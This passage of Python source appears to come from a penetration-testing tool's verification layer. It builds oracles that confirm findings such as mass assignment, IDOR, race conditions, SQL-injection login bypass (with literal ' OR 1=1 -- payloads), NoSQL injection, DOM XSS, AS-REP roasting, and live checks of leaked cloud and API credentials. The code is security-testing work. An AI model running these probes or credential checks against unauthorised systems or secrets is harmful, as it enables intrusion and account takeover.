    writer = http_put_json if method == "put" else http_patch_json
    _base = f"{urlsplit(collection_url).scheme}://{urlsplit(collection_url).netloc}"

    def _is_set(stored: Any) -> bool:
        # MySQL and SQLite keep a boolean as 1.
        return str(stored) == str(value) or (value is True and stored == 1)

    async def _read_field(url: str, headers: dict[str, str]) -> Any:
        status, _, body = await http_get(session, url, headers=headers)
        if status != 200 or not body:
            return _MISSING
        try:
            data = json.loads(body)
        except (ValueError, TypeError):
            return _MISSING
        return _dig(data, field)

    async def _own_record_url(captured: dict[str, Any], headers: dict[str, str]) -> str | None:
        uid = captured.get("user_id")
        if uid is not None:
            return user_template.replace("{id}", str(uid))
        ident = captured.get(identity_field)
        if not ident:
            return None
        status, _, body = await http_get(session, collection_url, headers=headers)
        if status != 200 or not body:
            return None
        try:
            data = json.loads(body)
        except (ValueError, TypeError):
            return None
        rows: Any = data
        if own_record and isinstance(data, dict):
            rows = [data, data.get("user"), data.get("data")]
        elif isinstance(data, dict):
            for key in ("users", "data", "items", "results"):
                if isinstance(data.get(key), list):
                    rows = data[key]
                    break
        if not isinstance(rows, list):
            return None
        for row in rows:
            if isinstance(row, dict) and str(row.get(identity_field)) == str(ident):
                rid = row.get("id") or row.get("user_id")
                if rid is not None:
                    return user_template.replace("{id}", str(rid))
        return None

    async def _registered_with(extra: dict[str, Any]) -> Any:
        """Register an account carrying ``extra`` and read the field off its stored record."""
        from engine.probes.auth.runner import _extract_token, _extract_user_id, _parse_json
        from engine.probes.web.mass_assignment import _build_baseline, _random_email

        account = _build_baseline(_random_email())
        # The slash the probe used: some routers only know one of the two forms.
        target = (finding.get("target") or "").strip()
        signup_url = target if target.rstrip("/") == collection_url.rstrip("/") else collection_url
        status, _, body = await http_post_json(session, signup_url, {**account, **extra})
        if status not in (200, 201):
            return _MISSING
        # The field is read back, never taken from this answer: it may repeat what was sent.
        answer = _parse_json(body)
        token = _extract_token(answer)
        captured = {"token": token} if token else await _test_account(session, _base, intensity, email=account["email"], password=account["password"])
        uid = _extract_user_id(answer) or (captured or {}).get("user_id")
        if uid is None:
            return _MISSING
        return await _read_field(user_template.replace("{id}", str(uid)), auth_headers(captured))

    async def signup_attempt() -> bool:
        from engine.probes._safety import may_create_accounts
        from engine.probes.web.mass_assignment import _is_elevated

        if _is_safe_mode(intensity) or not may_create_accounts():
            return False
        plain = await _registered_with({})
        if plain is _MISSING or _is_elevated(field, value, plain):
            return False
        return _is_elevated(field, value, await _registered_with({field: value}))

    async def attempt() -> bool:
        captured = await _test_account(session, _base, intensity)
        if not captured:
            return False
        headers = auth_headers(captured)
        if "{id}" in user_template:
            write_url = read_url = await _own_record_url(captured, headers)
        else:
            write_url, read_url = user_template, own_record
        if not write_url or not read_url:
            return False
        # Baseline must be readable and non-privileged for the escalation to mean anything.
        baseline = await _read_field(read_url, headers)
        if baseline is _MISSING or _is_set(baseline):
            return False
        await writer(session, write_url, {field: value}, headers=headers)
        return _is_set(await _read_field(read_url, headers))

    signup = method == "post"
    return IdempotentReplayOracle.for_intensity(
        signup_attempt if signup else attempt,
        intensity,
        kind=OracleKind.server_state,
        diff_builder=_mass_assignment_signup_diff if signup else _mass_assignment_diff,
    )


def _sequential_idor_diff(passed: bool, successes: int, attempts: int) -> str:
    """Honest evidence wording for the sequential-IDOR oracle, both branches.

    The proof is that ONE authenticated session read two or more sequential ids
    that returned 200 with DISTINCT identity-field values which a request with no
    account did not get. An app that correctly denies cross-account access returns
    401/403 for the other ids or hands back identical/own-only data, so neither
    earns a verdict.
    """
    if passed:
        return (
            "sequential_idor: one authenticated session read two or more "
            "sequential ids returning 200 with DISTINCT identity-field values "
            f"that a request with no account did not get ({successes}/{attempts}); one account "
            f"reads records about other people; {_MEMBERS_MAY_BE_MEANT_TO}"
        )
    return (
        "sequential_idor: the session did not read two distinct records that are closed to a "
        f"request with no account ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_sequential_idor_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Sequential-IDOR oracle (one identity walks sequential ids, differential).

    Acquires ONE authenticated session and GETs two or more sequential ids from
    ``url_template`` (``http://host/api/users/{id}``), PASSing iff at least two ids
    return 200 with DISTINCT identity-field values (email/username/...), N/N. Two
    distinct records readable by a single account is proof the endpoint checks id
    existence but not ownership. That members should not see them is the reader's
    call, and the receipt says so. An
    app that correctly denies cross-account access returns 401/403 for the other
    ids, or hands back identical/own-only data, so fewer than two distinct records
    are readable and the oracle abstains rather than earn a false positive. Each
    record is also requested with no account, and what that shows is public (blog
    authors, a product catalogue) and does not count. The API sits behind auth, so
    it acquires a session first (mirroring the stored-XSS oracle). Read-only GETs;
    reuses OracleKind.differential (an attacker-vs-control identity differential
    across ids).
    """
    from engine.probes.primitives import http_get
    from engine.probes.web.idor_sequential import _extract_identity, _parse_json
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url_template = ((recipe or {}).get("url_template") or "").strip()
    ids = (recipe or {}).get("ids")
    if "{id}" not in url_template or not isinstance(ids, list) or not ids:
        return None
    identity_fields = (recipe or {}).get("identity_fields") or ("email", "username", "userId", "name")
    _base = f"{urlsplit(url_template).scheme}://{urlsplit(url_template).netloc}"
    _headers = _account_headers(session, _base, intensity)

    def _distinct_count(identities: list[dict[str, str]]) -> int:
        best = 0
        for field in identity_fields:
            values = {ident[field] for ident in identities if field in ident}
            best = max(best, len(values))
        return best

    def _identity(status: int, body: str) -> dict[str, str]:
        payload = _parse_json(body) if status == 200 and body else None
        return {k: v for k, v in _extract_identity(payload).items() if k in identity_fields}

    async def attempt() -> bool:
        private: list[dict[str, str]] = []
        async with _anonymous_client(session) as anonymous:
            for rid in ids:
                url = url_template.replace("{id}", str(rid))
                astatus, _, abody = await http_get(anonymous, url)
                public = _identity(astatus, abody)
                # Everything asked about is public: no reason to make an account.
                if _gave_no_answer(astatus) or public.keys() >= set(identity_fields):
                    continue
                status, _, body = await http_get(session, url, headers=await _headers())
                hidden = {k: v for k, v in _identity(status, body).items() if public.get(k) != v}
                # A name alone is also what a product or a category has.
                if hidden.keys() - {"name"}:
                    private.append(hidden)
        return _distinct_count(private) >= 2

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_sequential_idor_diff,
    )


def _race_condition_diff(passed: bool, successes: int, attempts: int) -> str:
    if passed:
        return (
            "race_condition: sent one after the other, the second identical request was refused; sent "
            f"together by a new account, more than one was accepted ({successes}/{attempts}); uniqueness check is non-atomic"
        )
    return (
        "race_condition: either a repeat is accepted anyway, so the action is not single-use, or the concurrent "
        f"burst did not land multiple API writes ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_race_condition_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """TOCTOU oracle: a request that is refused when repeated in sequence is
    accepted more than once when sent as a burst.

    The sequential pair comes first. A feedback form takes any number of posts, so
    a burst of accepted ones shows no race there, and the oracle stops after two
    requests. Every attempt then uses a new account, because the one before has
    spent its single use. SPA HTML 200s (Angular fallback for unknown paths) do
    not count, which is the Juice Shop ``/coupons/redeem`` false-positive class.
    An atomically gated endpoint accepts one write and 409/429s the rest, so the
    oracle abstains. Reuses OracleKind.idempotent_replay.
    """
    from engine.probes.auth.runner import auth_headers
    from engine.probes.primitives import charge_burst, http_post_json, suppress_request_jitter
    from engine.probes.web.race_condition import _is_api_mutation_response, _refuses_repeat
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    payload = (recipe or {}).get("payload")
    if not url.startswith("http") or not isinstance(payload, dict):
        return None
    try:
        burst = int((recipe or {}).get("burst_size") or 8)
    except (TypeError, ValueError):
        burst = 8
    burst = max(2, min(burst, 16))
    _base = f"{urlsplit(url).scheme}://{urlsplit(url).netloc}"
    single_use: bool | None = None

    async def _new_account_headers() -> dict[str, str]:
        captured = await _test_account(session, _base, intensity)
        return auth_headers(captured) if captured else {}

    async def _send(headers: dict[str, str]) -> tuple[int, dict[str, str], str]:
        return await http_post_json(session, url, payload, headers=headers)

    async def attempt() -> bool:
        nonlocal single_use
        if single_use is None:
            headers = await _new_account_headers()
            single_use = _is_api_mutation_response(*await _send(headers)) and _refuses_repeat(*await _send(headers))
        if not single_use:
            return False
        headers = await _new_account_headers()
        # Spread out to the scan's rate the requests never meet, so they leave together and are paid for afterwards.
        with suppress_request_jitter(session):
            results = await asyncio.gather(*(_send(headers) for _ in range(burst)))
        await charge_burst(session, burst)
        return sum(1 for r in results if _is_api_mutation_response(*r)) > 1

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.idempotent_replay,
        diff_builder=_race_condition_diff,
    )


_TOKEN_TEXT = re.compile(r"\bbearer\s+(?=\S*\d)[\w.~+/=-]{16,}|\beyJ[\w-]{5,}\.[\w-]+\.", re.I)


def _hands_out_token(body: str | None) -> bool:
    """Whether a login answer carries a token, and not just the word for one."""
    from engine.probes.auth.runner import TOKEN_KEYS

    if _TOKEN_TEXT.search(body or ""):
        return True
    names = {name.lower() for name in (*TOKEN_KEYS, "sessionToken", "session_token")}
    try:
        stack = [json.loads(body or "")]
    except (ValueError, RecursionError):
        return False
    while stack:
        cur = stack.pop()
        if isinstance(cur, list):
            stack.extend(cur)
        elif isinstance(cur, dict):
            if any(k.lower() in names and isinstance(v, str) and re.fullmatch(r"\S+", v) for k, v in cur.items()):
                return True
            stack.extend(cur.values())
    return False


def _sqli_login_bypass_diff(passed: bool, successes: int, attempts: int) -> str:
    if passed:
        return f"sqli_login_bypass: the injection payload returned an auth token while its false twin did not ({successes}/{attempts}); login auth bypassed."
    return (
        f"sqli_login_bypass: no token-vs-no-token differential between the injection "
        f"payload and its false twin ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_sqli_login_bypass_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """SQLi login-bypass oracle (token-vs-false-twin differential).

    Re-sends the injection payload in the username/email field with a junk
    password and PASSes iff the response carries an authentication token that the
    payload's FALSE twin (e.g. ' OR 1=2 --) does NOT, N/N. A login that is not
    injectable returns no token for either payload, so the oracle abstains. The
    verdict is the token differential, never the HTTP status alone. Reuses
    OracleKind.differential.
    """
    from engine.probes.primitives import http_post_form, http_post_json
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or "").strip()
    ufield = (recipe or {}).get("username_field")
    pfield = (recipe or {}).get("password_field") or "password"
    true_payload = (recipe or {}).get("true_payload")
    false_payload = (recipe or {}).get("false_payload")
    if not url.startswith("http") or not ufield or not true_payload or not false_payload:
        return None
    dummy_pw = "ptai-canary-not-a-real-password"
    # The probe may have emitted a (shape, payload) combo that tripped a non-token
    # detection signal but returns no token on replay (e.g. a form POST to a
    # JSON-only login). Try the recipe's combo first, then a couple of canonical
    # token-returning combos, passing on the FIRST that yields a token its false
    # twin does not. Short-circuits, so a real bypass costs only a few requests.
    combos = [((recipe or {}).get("shape"), true_payload, false_payload)]
    for tp, fp in (("' OR 1=1 --", "' OR 1=2 --"), ("' OR '1'='1", "' OR '1'='2")):
        combos.append(("json", tp, fp))

    benign_user = "ptai-no-such-user-9z7q@example.invalid"

    def _has_token(status: int, body: str | None) -> bool:
        # An auth token in the body is the bypass signal. The word alone also
        # stands in error texts ("Authentication failed near ..."). A
        # cookie check is deliberately NOT used: many apps (Juice Shop) mint a
        # session cookie on every response including failed logins.
        return status in (200, 201) and _hands_out_token(body)

    async def attempt() -> bool:
        # The control is a BENIGN, non-injection login (a non-existent user), NOT
        # the SQL false-twin: a comment-based bypass (... --) logs in regardless of
        # whether the OR is true or false, so the twin bypasses too and erases the
        # differential. A normal failed login is the correct control.
        for shape, tp, _fp in combos:
            poster = http_post_form if shape == "form" else http_post_json
            tstatus, _, tbody = await poster(session, url, {ufield: tp, pfield: dummy_pw})
            if not _has_token(tstatus, tbody):
                continue
            cstatus, _, cbody = await poster(session, url, {ufield: benign_user, pfield: dummy_pw})
            if not _has_token(cstatus, cbody):
                return True
        return False

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_sqli_login_bypass_diff,
    )


# Read-only identity endpoints, one per provider. Each is the cheapest call
# that answers "is this credential valid" and nothing else: no listing, no
# mutation, no data pulled beyond the account's own identity. `header` is a
# format string applied to the secret.
_CREDENTIAL_PROVIDERS: dict[str, dict[str, Any]] = {
    "github": {
        "url": "https://api.github.com/user",
        "header_name": "Authorization",
        "header_fmt": "Bearer {secret}",
    },
    "gitlab": {
        "url": "https://gitlab.com/api/v4/user",
        "header_name": "PRIVATE-TOKEN",
        "header_fmt": "{secret}",
    },
    "openai": {
        "url": "https://api.openai.com/v1/models",
        "header_name": "Authorization",
        "header_fmt": "Bearer {secret}",
    },
    "stripe": {
        "url": "https://api.stripe.com/v1/account",
        "header_name": "Authorization",
        "header_fmt": "Bearer {secret}",
    },
    "aws": {
        "kind": "aws_sts",
        "url": "https://sts.amazonaws.com/",
    },
    "azure": {
        "url": "https://management.azure.com/subscriptions?api-version=2022-12-01",
        "header_name": "Authorization",
        "header_fmt": "Bearer {secret}",
    },
    "gcp": {
        "kind": "gcp_tokeninfo",
        "url": "https://oauth2.googleapis.com/tokeninfo",
    },
}

_STS_PAYLOAD = "Action=GetCallerIdentity&Version=2011-06-15"
_REJECT_STATUSES = (400, 401, 403)


def _aws4_sts_authorization(access_key_id: str, secret: str, host: str, amz_date: str) -> str:
    """Sign STS GetCallerIdentity. Identity only: no List*, no mutation."""
    region = "us-east-1"
    service = "sts"
    date_stamp = amz_date[:8]
    canonical_headers = f"content-type:application/x-www-form-urlencoded\nhost:{host}\nx-amz-date:{amz_date}\n"
    signed_headers = "content-type;host;x-amz-date"
    payload_hash = hashlib.sha256(_STS_PAYLOAD.encode()).hexdigest()
    canonical = f"POST\n/\n\n{canonical_headers}\n{signed_headers}\n{payload_hash}"
    scope = f"{date_stamp}/{region}/{service}/aws4_request"
    string_to_sign = f"AWS4-HMAC-SHA256\n{amz_date}\n{scope}\n{hashlib.sha256(canonical.encode()).hexdigest()}"

    def _hmac(key: bytes, msg: str) -> bytes:
        return hmac.new(key, msg.encode(), hashlib.sha256).digest()

    k_date = _hmac(("AWS4" + secret).encode(), date_stamp)
    k_region = hmac.new(k_date, region.encode(), hashlib.sha256).digest()
    k_service = hmac.new(k_region, service.encode(), hashlib.sha256).digest()
    k_signing = hmac.new(k_service, b"aws4_request", hashlib.sha256).digest()
    signature = hmac.new(k_signing, string_to_sign.encode(), hashlib.sha256).hexdigest()
    return f"AWS4-HMAC-SHA256 Credential={access_key_id}/{scope}, SignedHeaders={signed_headers}, Signature={signature}"


def _with_access_token(url: str, token: str) -> str:
    parsed = urlparse(url)
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    query["access_token"] = token
    return urlunparse(parsed._replace(query=urlencode(query)))


def _corrupt_secret(secret: str) -> str:
    """Deterministically damage a credential so it cannot still be valid.

    Rotates the characters of the middle third by one position in a fixed
    alphabet. Editing the middle rather than an end keeps any prefix the
    provider uses for routing (``ghp_``, ``sk-``) intact, so the corrupted
    twin reaches the same validation path as the real one and a rejection
    means "bad credential", not "malformed request".
    """
    if len(secret) < 12:
        return secret[::-1] + "x"
    third = len(secret) // 3
    lo, hi = third, third * 2
    rotated = "".join("0" if c == "9" else "a" if c == "z" else "A" if c == "Z" else chr(ord(c) + 1) if c.isalnum() else c for c in secret[lo:hi])
    return secret[:lo] + rotated + secret[hi:]


def _leaked_credential_diff(passed: bool, successes: int, attempts: int) -> str:
    if passed:
        return (
            "leaked_credential: the leaked secret authenticated against its "
            f"provider's identity endpoint while a corrupted copy of the same "
            f"secret was rejected ({successes}/{attempts}); the credential is "
            "live, not merely well-formed"
        )
    return (
        f"leaked_credential: the secret did not authenticate, or the endpoint accepted a corrupted copy too ({successes}/{attempts}); abstain, not a refutation"
    )


def _build_leaked_credential_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Prove a leaked credential is live (WITH-vs-CORRUPTED differential).

    ptai's README compares itself to TruffleHog confirming a secret by logging
    in with it, while only ever doing the first half: finding the string. This
    closes that. It is also the first oracle whose proof is not an HTTP response
    from the engagement target.

    The corrupted twin is what makes it sound. Sending one credential and
    getting a 200 proves nothing: plenty of endpoints answer 200 regardless.
    The oracle passes only when the real secret is ACCEPTED and a deliberately
    damaged copy of it is REJECTED, which is the same shape as the
    trusted-header oracle's with/without differential.

    Off by default. Verification talks to a third-party host, which is outside
    the engagement target by definition, so it runs only when the engagement
    opted in via ``verify_credentials``. Without that it returns None and the
    finding honestly stays a candidate.
    """
    from engine.probes.primitives import _session_extras, http_get
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    r = recipe or {}
    secret = (r.get("secret") or "").strip()
    provider = (r.get("provider") or "").strip().lower()
    if not secret or not provider:
        return None

    profile = dict(_CREDENTIAL_PROVIDERS.get(provider) or {})
    # A recipe may override the endpoint. Tests point it at a local server so
    # the suite never contacts a real provider.
    if r.get("verify_url"):
        if profile:
            profile["url"] = r["verify_url"]
            if r.get("header_name"):
                profile["header_name"] = r["header_name"]
            if r.get("header_fmt"):
                profile["header_fmt"] = r["header_fmt"]
        else:
            profile = {
                "url": r["verify_url"],
                "header_name": r.get("header_name") or "Authorization",
                "header_fmt": r.get("header_fmt") or "Bearer {secret}",
            }
    if not profile:
        return None

    extras = _session_extras(session)
    if not (extras and extras.get("verify_credentials")):
        return None

    decoy = _corrupt_secret(secret)
    if decoy == secret:
        return None

    kind = profile.get("kind") or "header"
    url = profile["url"]

    if kind == "aws_sts":
        access_key_id = (r.get("access_key_id") or "").strip()
        if not access_key_id:
            return None
        from engine.probes.primitives import http_post_raw

        host = urlparse(url).netloc

        async def attempt() -> bool:
            amz_date = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")

            async def _call(key_secret: str) -> int:
                auth = _aws4_sts_authorization(access_key_id, key_secret, host, amz_date)
                status, _, _ = await http_post_raw(
                    session,
                    url,
                    _STS_PAYLOAD,
                    headers={
                        "Content-Type": "application/x-www-form-urlencoded",
                        "X-Amz-Date": amz_date,
                        "Authorization": auth,
                        "Host": host,
                    },
                )
                return status

            real_status = await _call(secret)
            fake_status = await _call(decoy)
            return 200 <= real_status < 300 and fake_status in _REJECT_STATUSES

    elif kind == "gcp_tokeninfo":

        async def attempt() -> bool:
            real_status, _, _ = await http_get(session, _with_access_token(url, secret))
            fake_status, _, _ = await http_get(session, _with_access_token(url, decoy))
            return 200 <= real_status < 300 and fake_status in _REJECT_STATUSES

    else:
        name = profile["header_name"]
        fmt = profile["header_fmt"]

        async def attempt() -> bool:
            real_status, _, _ = await http_get(session, url, headers={name: fmt.format(secret=secret)})
            fake_status, _, _ = await http_get(session, url, headers={name: fmt.format(secret=decoy)})
            return 200 <= real_status < 300 and fake_status in _REJECT_STATUSES

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_leaked_credential_diff,
    )


def _asrep_status(dc: str, domain: str, principal: str) -> str:
    """KDC client used by the asrep oracle. Tests monkeypatch this name."""
    from engine.probes.ad.asrep import asrep_status

    return asrep_status(dc, domain, principal)


def _asrep_diff(passed: bool, successes: int, attempts: int) -> str:
    if passed:
        return f"asrep: principal returned an AS-REP without preauth while the control principal still required preauth ({successes}/{attempts})"
    return f"asrep: victim did not roast, or the control principal also returned an AS-REP ({successes}/{attempts}); abstain, not a refutation"


def _build_asrep_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Prove an account is AS-REP roastable (victim vs krbtgt control)."""
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    r = recipe or {}
    dc = (r.get("dc") or "").strip()
    domain = (r.get("domain") or "").strip()
    principal = (r.get("principal") or "").strip()
    control = (r.get("control_principal") or "krbtgt").strip()
    if not dc or not domain or not principal:
        return None

    async def ask(name: str) -> str:
        if not await _may_send(session, f"kerberos://{dc}"):
            return "not sent"
        return await asyncio.to_thread(_asrep_status, dc, domain, name)

    async def attempt() -> bool:
        return await ask(principal) == "asrep" and await ask(control) in ("preauth_required", "unknown")

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
        diff_builder=_asrep_diff,
    )


_DESER_ATTACK_MARKERS: tuple[str, ...] = (
    "Infinite loop detected",
    "Script execution timed out",
    "temporarily not available",
    "JavaScript heap",
    "out of memory",
)


def _shows_deser_marker(body: str) -> bool:
    return any(m in (body or "") for m in _DESER_ATTACK_MARKERS)


def _loop_switched_off(body: dict[str, Any]) -> dict[str, Any] | None:
    """The attack body with ``while(true)`` turned into ``while(false)``, or None
    if it holds no such loop."""
    twin = {k: v.replace("while(true)", "while(false)") if isinstance(v, str) else v for k, v in body.items()}
    return twin if twin != body else None


def _build_deserialization_bounded_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """Bounded deserialization oracle: attack payload vs control body.

    The attack must produce a crash/timeout/loop marker (503, 500, transport
    timeout, or a known sandbox error). The control body must stay 2xx without
    those markers. Proof is the differential, not a shell gadget.

    A 500 alone also comes from a parser or firewall that dislikes the text, so
    the same code with its loop switched off has to be fine: then only running it
    makes the difference. A dropped connection counts only after the wait a
    running loop causes.
    """
    from engine.probes.primitives import http_post_json
    from engine.probes.web._shared import SendClock
    from engine.probes.web.deserialization import _DOS_TIME_S
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    attack_body = (recipe or {}).get("attack_body")
    control_body = (recipe or {}).get("control_body")
    if not url.startswith("http") or not isinstance(attack_body, dict) or not isinstance(control_body, dict):
        return None
    twin_body = _loop_switched_off(attack_body)

    async def _stays_fine(body: dict[str, Any]) -> bool:
        status, _, text = await http_post_json(session, url, body)
        return 200 <= status < 300 and not _shows_deser_marker(text)

    async def attempt() -> bool:
        clock: Any = SendClock(session)
        a_status, _, a_body = await http_post_json(clock, url, attack_body)
        hung = a_status == 0 and clock.sent is not None and time.monotonic() - clock.sent >= _DOS_TIME_S
        crashed = twin_body is not None and (hung or a_status in (500, 503))
        if not crashed and not _shows_deser_marker(a_body):
            return False
        return await _stays_fine(control_body) and (twin_body is None or await _stays_fine(twin_body))

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
    )


def _nosql_auth_hit(status: int, body: str) -> bool:
    if status != 200:
        return False
    return _hands_out_token(body) or ('"email"' in (body or "") and '"role"' in (body or ""))


def _build_nosql_injection_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """NoSQL operator vs junk-control differential.

    The true payload must return a token/user body; the control payload must
    not. A login that hands tokens to both abstains. So does a list that ignores
    parameters it does not know: ``email[$ne]`` is one to it, and so is the same
    name with an operator no database has.
    """
    from engine.probes.primitives import http_get
    from engine.probes.web._shared import operator_url
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    template = ((recipe or {}).get("url_template") or "").strip()
    true_payload = (recipe or {}).get("true_payload")
    control_payload = (recipe or {}).get("control_payload")
    if "{payload}" not in template or not template.startswith("http") or not true_payload or not control_payload:
        return None

    controls = {str(control_payload), re.sub(r"\$\w+", "$ptai", str(true_payload), count=1)} - {str(true_payload)}

    async def hits(payload: str) -> bool:
        status, _, body = await http_get(session, operator_url(template, payload))
        return _nosql_auth_hit(status, body)

    async def attempt() -> bool:
        if not await hits(str(true_payload)):
            return False
        for control in sorted(controls):
            if await hits(control):
                return False
        return True

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.differential,
    )


def _build_dom_xss_oracle(recipe: dict[str, Any] | None, finding: dict[str, Any], session: Any, intensity: str):
    """DOM XSS oracle: canary dialog on the attack URL, none on the control.

    Re-navigates both URLs in a real browser. Proof is the dialog differential,
    never the original finding. Playwright missing → every attempt fails (abstain).
    """
    from engine.probes.web.dom_xss import collect_dialog_messages
    from engine.receipt import OracleKind
    from engine.verifier import IdempotentReplayOracle

    url = ((recipe or {}).get("url") or finding.get("target") or "").strip()
    control_url = ((recipe or {}).get("control_url") or "").strip()
    canary = (recipe or {}).get("canary") or ""
    if not url.startswith("http") or not control_url.startswith("http") or not canary:
        return None

    def _hit(messages: list[str]) -> bool:
        return any(canary in (m or "") for m in messages)

    async def attempt() -> bool:
        attack_msgs = await collect_dialog_messages(url)
        control_msgs = await collect_dialog_messages(control_url)
        return _hit(attack_msgs) and not _hit(control_msgs)

    return IdempotentReplayOracle.for_intensity(
        attempt,
        intensity,
        kind=OracleKind.canary,
    )


# Recipe kind -> builder. Register a new bug class here.
_RECIPE_BUILDERS = {
    "leaked_credential": _build_leaked_credential_oracle,
    "http_reflect": _build_http_reflect_oracle,
    "open_redirect": _build_open_redirect_oracle,
    "differential": _build_differential_oracle,
    "error_signature": _build_error_signature_oracle,
    "mcp_exposure": _build_mcp_exposure_oracle,
    "sqli_boolean_blind": _build_sqli_boolean_blind_oracle,
    "sqli_login_bypass": _build_sqli_login_bypass_oracle,
    "ssti": _build_ssti_oracle,
    "stored_ssti": _build_stored_ssti_oracle,
    "path_traversal": _build_path_traversal_oracle,
    "data_exposure": _build_data_exposure_oracle,
    "http_desync": _build_http_desync_oracle,
    "trusted_header_bypass": _build_trusted_header_oracle,
    "jwt_alg_none": _build_jwt_alg_none_oracle,
    "stored_xss": _build_stored_xss_oracle,
    "host_header_poison": _build_host_header_oracle,
    "xxe": _build_xxe_oracle,
    "type_confusion": _build_type_confusion_oracle,
    "ssrf": _build_ssrf_oracle,
    "mass_assignment": _build_mass_assignment_oracle,
    "sequential_idor": _build_sequential_idor_oracle,
    "race_condition": _build_race_condition_oracle,
    "asrep": _build_asrep_oracle,
    "dom_xss": _build_dom_xss_oracle,
    "deserialization_bounded": _build_deserialization_bounded_oracle,
    "nosql_injection": _build_nosql_injection_oracle,
}


def _parse_recipe(finding: dict[str, Any]) -> dict[str, Any] | None:
    raw = finding.get("verification_recipe")
    if not raw:
        return None
    if isinstance(raw, dict):
        return raw
    try:
        parsed = json.loads(raw)
        return parsed if isinstance(parsed, dict) else None
    except (ValueError, TypeError):
        return None


def build_oracle_from_finding(finding: dict[str, Any], session: Any, intensity: str = "normal"):
    """Return an Oracle for a finding, or None.

    Requires a probe-emitted ``verification_recipe`` (generic dispatch). A finding
    with no recipe — including one whose only reflect-y signal is its LLM-authored
    title — cannot be soundly verified, so it honestly stays a candidate. Building
    an oracle off a title would let an LLM assertion earn a verdict, which the
    product law forbids.
    """
    recipe = _parse_recipe(finding)
    kind = recipe.get("oracle") if recipe else None
    if not isinstance(kind, str) or kind not in _RECIPE_BUILDERS:
        return None
    try:
        return _RECIPE_BUILDERS[kind](recipe, finding, session, intensity)
    except (AttributeError, TypeError, ValueError) as exc:
        # One recipe with a broken URL must not end the check of the findings after it.
        logger.warning("%s recipe cannot be used: %s", kind, exc)
        return None
